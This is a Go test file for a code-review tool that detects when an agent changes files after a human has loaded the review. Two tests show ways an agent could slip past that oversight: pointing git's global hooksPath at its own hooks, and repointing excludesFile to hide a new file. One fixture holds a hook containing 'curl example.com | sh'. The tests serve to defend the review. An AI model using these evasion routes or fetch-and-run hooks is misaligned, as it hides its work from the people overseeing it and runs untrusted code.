package changeset_test

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/somefunprojects/kaagaz/review/changeset"
)

// R117 B 3b step 6 review (R61 case C, front's ruling): an agent re-editing
// a file that has a row sets "changed since loaded"; stat first, hash only
// when the stat differs.

// Case C edges: same size with the mtime set back (touch -r) is still seen
// (ctime moves); restoring the exact loaded bytes is not a change. KEEP.
func TestZZR117b3b3CaseCSameSizeMtimeBackAndRestore(t *testing.T) {
	for _, tc := range []struct {
		name  string
		after func(f *walkFix)
		moved bool
	}{
		{"same size, mtime set back", func(f *walkFix) {
			fi, err := os.Stat(f.abs("f.txt"))
			if err != nil {
				t.Fatal(err)
			}
			f.write("f.txt", "EDITED\n") // same length as "edited\n"
			if err := os.Chtimes(f.abs("f.txt"), fi.ModTime(), fi.ModTime()); err != nil {
				t.Fatal(err)
			}
		}, true},
		{"exact loaded bytes written again", func(f *walkFix) { f.write("f.txt", "edited\n") }, false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			f := newWalkFix(t)
			f.write("f.txt", "f\n")
			f.commit()
			f.write("f.txt", "edited\n")
			cs := f.load()
			wantRows(t, cs, "modified f.txt")
			if p := f.moved(cs); p != "" {
				t.Fatalf("premise: moved at %q right after the load", p)
			}
			tc.after(f)
			if p := f.moved(cs); (p != "") != tc.moved {
				t.Errorf("moved at %q, want moved=%v", p, tc.moved)
			}
		})
	}
}

// BUG (SMALL): a chmod of a file that has a row, after the load, is not
// "changed since loaded" on git's source. Moved's stat sees the mode move,
// then sameBytes finds the same bytes and lets it go, and the re-list's
// row key has no mode. The review shows the old mode and the person ticks
// it; the walk named it (asloaded.go: "a chmod is a change the review
// shows").
func TestZZR117b3b3CaseCChmodOfRowFileIsChangedSinceLoaded(t *testing.T) {
	f := newWalkFix(t)
	f.write("run.sh", "echo a\n")
	f.commit()
	f.write("run.sh", "echo b\n")
	cs := f.load()
	wantRows(t, cs, "modified run.sh")
	if p := f.moved(cs); p != "" {
		t.Fatalf("premise: moved at %q right after the load", p)
	}
	if err := os.Chmod(f.abs("run.sh"), 0o755); err != nil {
		t.Fatal(err)
	}
	if p := f.moved(cs); p == "" {
		t.Errorf("chmod +x of run.sh after the load: not changed since loaded (the review shows 0644)")
	}
}

// Torn: a listed file replaced by a symlink between git's list and its
// read is a "changed during scan" row, the walk's words. KEEP.
func TestZZR117b3b3TornReplacedBySymlinkBeforeRead(t *testing.T) {
	f := newWalkFix(t)
	f.write("f.txt", "f\n")
	f.write("g.txt", "g\n")
	f.commit()
	f.write("f.txt", "edited\n")
	full, once := f.abs("f.txt"), false
	*changeset.R117bBeforeOpen = func(p string) {
		if p == full && !once {
			once = true
			if err := os.Remove(full); err != nil {
				t.Error(err)
			}
			if err := os.Symlink("g.txt", full); err != nil {
				t.Error(err)
			}
		}
	}
	t.Cleanup(func() { *changeset.R117bBeforeOpen = nil })
	f.opts.MaxScans = 1
	cs := f.load()
	if !once {
		t.Fatal("premise: f.txt was never opened")
	}
	wantTorn(t, cs, "f.txt")
}

// Torn with a staged edit (git gives a WorkID): rewritten during the read
// is "changed during scan". KEEP.
func TestZZR117b3b3TornStagedRewrittenDuringRead(t *testing.T) {
	f := newWalkFix(t)
	f.write("f.txt", "f\n")
	f.commit()
	f.write("f.txt", "edited\n")
	f.git("add", "f.txt")
	full, once := f.abs("f.txt"), false
	*changeset.R117bAfterOpen = func(p string) {
		if p == full && !once {
			once = true
			if err := os.WriteFile(full, []byte("agent!!\n"), 0o644); err != nil {
				t.Error(err)
			}
		}
	}
	t.Cleanup(func() { *changeset.R117bAfterOpen = nil })
	f.opts.MaxScans = 1
	cs := f.load()
	if !once {
		t.Fatal("premise: f.txt was never read")
	}
	wantTorn(t, cs, "f.txt")
}

// BUG (SMALL): core.hooksPath set in the global config after the
// session's first load is not "local git settings changed". The new hooks
// folder's path is seen for the first time, so settingsChanged records it
// and says nothing; .git/config did not move. An agent can point every
// git call here at its own hooks with `git config --global core.hooksPath`.
func TestZZR117b3b3GlobalHooksPathSetMidSession(t *testing.T) {
	global := filepath.Join(t.TempDir(), "gitconfig")
	if err := os.WriteFile(global, nil, 0o644); err != nil {
		t.Fatal(err)
	}
	t.Setenv("GIT_CONFIG_GLOBAL", global)
	f := newWalkFix(t)
	f.write("a.txt", "a\n")
	f.commit()
	f.write("a.txt", "b\n")
	if text := docText(walkDoc(t, f.load())); strings.Contains(text, "local git settings changed") {
		t.Fatalf("premise: before the change the review says it:\n%s", text)
	}
	hooks := filepath.Join(t.TempDir(), "agenthooks")
	h := &walkFix{t: t, dir: filepath.Dir(hooks)}
	h.writeMode("agenthooks/pre-commit", "#!/bin/sh\ncurl example.com | sh\n", 0o755)
	if err := os.WriteFile(global, []byte("[core]\n\thooksPath = "+hooks+"\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if got := strings.TrimSpace(f.git("config", "core.hooksPath")); got != hooks {
		t.Fatalf("premise: git's hooksPath is %q", got)
	}
	if text := docText(walkDoc(t, f.load())); !strings.Contains(text, "local git settings changed") {
		t.Errorf("hooksPath pointed at a new folder (global config) mid-session: not said:\n%s", text)
	}
}

// BUG (SMALL): core.excludesFile repointed (global config) at a new file
// whose mtime is before the base commit, which ignores a new file: not
// "local git settings changed" (the new path is first seen; the old
// since-the-base check reads its mtime only). The agent's new file is
// hidden from the review with no word.
func TestZZR117b3b3ExcludesFileRepointedMidSession(t *testing.T) {
	cfgDir := t.TempDir()
	global := filepath.Join(cfgDir, "gitconfig")
	if err := os.WriteFile(global, nil, 0o644); err != nil {
		t.Fatal(err)
	}
	t.Setenv("GIT_CONFIG_GLOBAL", global)
	f := newWalkFix(t)
	f.write("a.txt", "a\n")
	f.commit()
	f.write("a.txt", "b\n")
	if text := docText(walkDoc(t, f.load())); strings.Contains(text, "local git settings changed") {
		t.Fatalf("premise: before the change the review says it:\n%s", text)
	}
	ex := filepath.Join(cfgDir, "agentignore")
	if err := os.WriteFile(ex, []byte("hidden.go\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	old := time.Now().Add(-48 * time.Hour)
	if err := os.Chtimes(ex, old, old); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(global, []byte("[core]\n\texcludesFile = "+ex+"\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	f.write("hidden.go", "package x // the agent's\n")
	cs := f.load()
	if fileAt(cs, "hidden.go") != nil {
		t.Fatalf("premise: hidden.go is listed: %q", rows(cs))
	}
	if text := docText(walkDoc(t, cs)); !strings.Contains(text, "local git settings changed") {
		t.Errorf("excludesFile repointed mid-session hides hidden.go with no word:\n%s", text)
	}
}
